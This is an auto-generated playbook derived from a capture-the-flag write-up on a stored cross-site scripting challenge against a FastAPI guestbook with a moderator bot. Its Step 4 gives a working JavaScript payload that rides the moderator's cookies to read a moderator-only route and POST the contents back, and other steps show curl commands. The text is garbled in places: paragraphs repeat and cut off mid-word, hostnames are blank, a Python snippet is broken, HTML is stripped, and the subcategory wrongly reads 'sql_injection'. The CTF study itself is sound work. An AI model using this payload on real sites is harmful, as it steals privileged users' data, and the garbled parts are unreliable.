# Stored for Later — Day 21, Web Exploitation (Stored XSS)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28475A277CE84954`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-21/web-day-07-stored-xss.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-21/web-day-07-stored-xss.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

The prompt was the same across all three modes (start.json, field prompt): Leave a little present in the guestbook. It only goes off when the reviewer stops by — good things come to those who wait. Read as challenge data, that is a precise hint: you plant something that lies dormant (stored), and it fires only when a reviewer opens it (an out-of-band privileged browser). That is the shape of a stored-XSS-to-admin challenge. What is delivered. Nothing to download. A base start returns one target: The host is a per-attempt subdomain behind Cloudflare (Server: cloudflare, Cache-Control: no-store on every response in the saved logs). The base app is a FastAPI site, Feedback Loop ("A very attentive inbox … A real moderator will open it in a real browser"); GET /healthz reports {"ok":true,"framework":"FastAPI","profile":"framework_fastapi_stored_xss"}. The question. One per target, always the

## Concept

The prompt was the same across all three modes (start.json, field prompt): Leave a little present in the guestbook. It only goes off when the reviewer stops by — good things come to those who wait. Read as challenge data, that is a precise hint: you plant something that lies dormant (stored), and it fires only when a reviewer opens it (an out-of-band privileged browser). That is the shape of a stored-XSS-to-admin challenge. What is delivered. Nothing to download. A base start returns one target: The host is a per-attempt subdomain behind Cloudflare (Server: cloudflare, Cache-Control: no-store on every response in the saved logs). The base app is a FastAPI site, Feedback Loop ("A very attentive inbox … A real moderator will open it in a real browser"); GET /healthz reports {"ok":true,"framework":"FastAPI","profile":"framework_fastapi_stored_xss"}. The question. One per target, always the

## Objective

Reproduce the documented solution for Stored for Later — Day 21, Web Exploitation (Stored XSS) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- Step 1 — read the app's own hint route
- Step 1 — read the app's own hint route (command 2)
- Step 1 — read the app's own hint route (command 3)

## Tools

curl, python, strings

## Phases

### analysis: 1. The task

The prompt was the same across all three modes (start.json, field prompt): Leave a little present in the guestbook. It only goes off when the reviewer stops by — good things come to those who wait. Read as challenge data, that is a precise hint: you plant something that lies dormant (stored), and it fires only when a reviewer opens it (an out-of-band privileged browser). That is the shape of a stored-XSS-to-admin challenge. What is delivered. Nothing to download. A base start returns one target:

Documented artifact:
targets: [ { "id": "Target 1", "url": "https://.2026.huntress.ctf.games/" } ]
deadline: null

**Expected:** returns one target: The host is a per-attempt subdomain behind Cloudflare (Server: cloudflare, Cache-Control: no-store on every response in the saved logs).

### analysis: Step 1 — read the app's own hint route

The site ships a JSON "clues" endpoint. On the base variant: This hands you the whole plan, and it is the key reason the challenge is tractable without guessing: feature_route /messages — where notes live; you POST to /api/messages. current_role analyst — you are *not* the moderator. moderator_data_route /support-3a6da4e3 — the route that holds the proof, but moderator-only. receipt_route_template /api/messages/{id}/evidence-1b9726 — where a note's receipt is stored. The hex suffixes on those tw

```bash
curl -s https:///api/clues
```

### analysis: Step 1 — read the app's own hint route (command 2)

The site ships a JSON "clues" endpoint. On the base variant: This hands you the whole plan, and it is the key reason the challenge is tractable without guessing: feature_route /messages — where notes live; you POST to /api/messages. current_role analyst — you are *not* the moderator. moderator_data_route /support-3a6da4e3 — the route that holds the proof, but moderator-only. receipt_route_template /api/messages/{id}/evidence-1b9726 — where a note's receipt is stored. The hex suffixes on those tw

Documented artifact:
{"framework":"FastAPI","feature_route":"/messages","current_role":"analyst",
 "moderation_workflow":"Submitted notes are opened in an authenticated moderator browser.",
 "moderator_data_route":"/support-3a6da4e3","receipt_route_template":"/api/messages/{id}/evidence-1b9726"}

### analysis: Step 1 — read the app's own hint route (command 3)

The site ships a JSON "clues" endpoint. On the base variant: This hands you the whole plan, and it is the key reason the challenge is tractable without guessing: feature_route /messages — where notes live; you POST to /api/messages. current_role analyst — you are *not* the moderator. moderator_data_route /support-3a6da4e3 — the route that holds the proof, but moderator-only. receipt_route_template /api/messages/{id}/evidence-1b9726 — where a note's receipt is stored. The hex suffixes on those tw

```bash
/api/clues                               GET
/api/messages                            POST
/messages/{feedback_id}                  GET
/messages-review/{feedback_id}           GET   (moderator only)
/support-3a6da4e3                         GET   (moderator only)
/api/messages/{feedback_id}/evidence-1b9726   POST
/_moderator/{token}/{feedback_id}        GET   (the moderator's own view, token-gated)
```

### analysis: Step 2 — confirm you cannot read the proof directly

So the proof sits behind the moderator's session. You cannot fetch it; you have to make the moderator fetch it for you. That is the pivot.

```bash
curl -s https:///support-3a6da4e3        # -> 403  "moderator only"
curl -s https:///messages-review/1       # -> 403  "moderator only"
```

### analysis: Step 3 — confirm the stored sink is not escaped

Post an empty note first to see the baseline, then read it back: The empty note renders as with No moderator receipt yet. — the baseline before any moderator visit. To learn which field is the sink, put a marker in name and the script in message in the *same* note (which is exactly what the payload note in step 5 does) and read it back: on our base variant that note (id 2) came back with the name HTML-escaped — inside &lt;b&gt;nm&lt;/b&gt; — but the message dropped into … raw, the / intact. That

```bash
curl -s -X POST https:///api/messages -H 'Content-Type: application/json' -d '{}'
# -> 201  {"id":1,"url":"/messages/1"}
curl -s https:///messages/1
# -> No moderator receipt yet.
```

### analysis: Step 4 — store a payload that makes the moderator relay the proof

The moderator bot opens /messages/{id} in an authenticated browser. So the stored script, running as the moderator, should: read the moderator-only data route, then POST its contents to the note's receipt route. The note id is the last path segment of the page the bot is viewing. The payload stored in message (and duplicated in an onerror handler as a fallback for the not executing): credentials:'include' is what carries the moderator's cookies to /support-3a6da4e3. The receipt body sends the fe

Documented artifact:

var i = location.pathname.split('/').pop();
fetch('/support-3a6da4e3', {credentials:'include'})
  .then(r => r.text())
  .then(t => fetch('/api/messages/'+i+'/evidence-1b9726',
       {method:'POST', credentials:'include',
        headers:{'Content-Type':'application/json'},
        body: JSON.stringify({evidence:t, data:t, content:t, receipt:t})}));

### analysis: Step 5 — store the note and poll for the receipt

(name carries the probe from step 3; it comes back escaped, which is how you confirm the sink is message, not name.) Then GET /messages/2 every ~1.5 s. After the moderator bot opens it (a few seconds later), the page's alert flips: That proof_ in the is the answer — submit it verbatim under proof-1.

```bash
curl -s -X POST https:///api/messages -H 'Content-Type: application/json' \
  -d '{"name":"nm","message":"…"}'
# -> 201  {"id":2,"url":"/messages/2"}
```

### analysis: Step 5 — store the note and poll for the receipt (command 2)

(name carries the probe from step 3; it comes back escaped, which is how you confirm the sink is message, not name.) Then GET /messages/2 every ~1.5 s. After the moderator bot opens it (a few seconds later), the page's alert flips: That proof_ in the is the answer — submit it verbatim under proof-1.

Documented artifact:
Moderator receiptproof_

### analysis: 7. Reproduce offline

The targets are gone (torn down after the attempt), so this cannot be re-run live. To inspect the exact bytes of the solve from the saved evidence, work on a copy — never run a tool in place on a saved attempt: Decode any saved response body (the body field is base64) and redact the proof while you read: start.json / mastery/start.json — the prompt, targets, questions (and the Mastery set tags). agent2_xss.py, helper_xss.py, helper2_xss.py — the exploit scripts (read-only inspection). web_l1/pro

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
SRC=challenges/day-07/web-exploitation-day-07-stored-xss
cp -r "$SRC" /tmp/xss-replay
cd /tmp/xss-replay
```

### analysis: 7. Reproduce offline (command 2)

The targets are gone (torn down after the attempt), so this cannot be re-run live. To inspect the exact bytes of the solve from the saved evidence, work on a copy — never run a tool in place on a saved attempt: Decode any saved response body (the body field is base64) and redact the proof while you read: start.json / mastery/start.json — the prompt, targets, questions (and the Mastery set tags). agent2_xss.py, helper_xss.py, helper2_xss.py — the exploit scripts (read-only inspection). web_l1/pro

```bash
$PY - ", dec(e.get("body")))
        print(">>>", e["method"], path, e["status"])
        print(body[:1500], "\n---")
EOF
```

## Lessons Learned

- The shipped web solver has no stored-XSS capability. proof_hunt.py answered none of the three
- Agent spin-up, not the exploit, cost the time. The base target was ready at +9 s (09:00:12),
- A broken-access-control racer was the wrong hypothesis — and ran too late to even test it.
- Do not hard-code /api/messages. The Time Trial's feature route was /feedback and the
- In a Mastery, check each target's class independently. Target 1 of this Mastery was a
- Check /api/clues and /openapi.json first. Both were free, unauthenticated, and together

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-21/web-day-07-stored-xss.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-21/web-day-07-stored-xss.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
